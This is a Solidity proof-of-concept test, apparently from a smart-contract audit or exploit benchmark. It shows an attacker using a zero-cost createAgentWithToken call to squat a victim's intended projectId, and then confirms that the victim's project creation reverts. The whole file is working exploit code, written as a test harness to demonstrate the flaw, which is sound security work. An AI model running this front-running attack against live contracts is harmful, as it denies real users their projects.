// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L04b2_r3 is ExhibitHarness {
    function exploit() internal override {
        // Admin adds mockToken as a payment address; create-agent cost defaults to 0
        blueprint.addPaymentAddress(address(mockToken));

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Probe before: victim creates a project with a different projectId
        bytes32 projectIdY = keccak256("victimProjectY");
        bytes memory dataY = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            projectIdY, "base64RecParam", "serverURL"
        );
        vm.prank(victim);
        bool okBefore = _probe("createProject", address(blueprint), dataY);
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker squats victim's intended projectId X via createAgentWithToken
        // (zero-cost path: paymentOpCostMp[token][CREATE_AGENT_OP] == 0, so no payment needed)
        bytes32 projectIdX = keccak256("victimProjectX");
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectIdX,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );

        // Probe after: victim tries to create project with projectId X, must revert
        bytes memory dataX = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            projectIdX, "base64RecParam", "serverURL"
        );
        vm.prank(victim);
        bool okAfter = _probe("createProject", address(blueprint), dataX);
        assertFalse(okAfter, "victim project creation should be blocked by squatted projectId");
    }
}
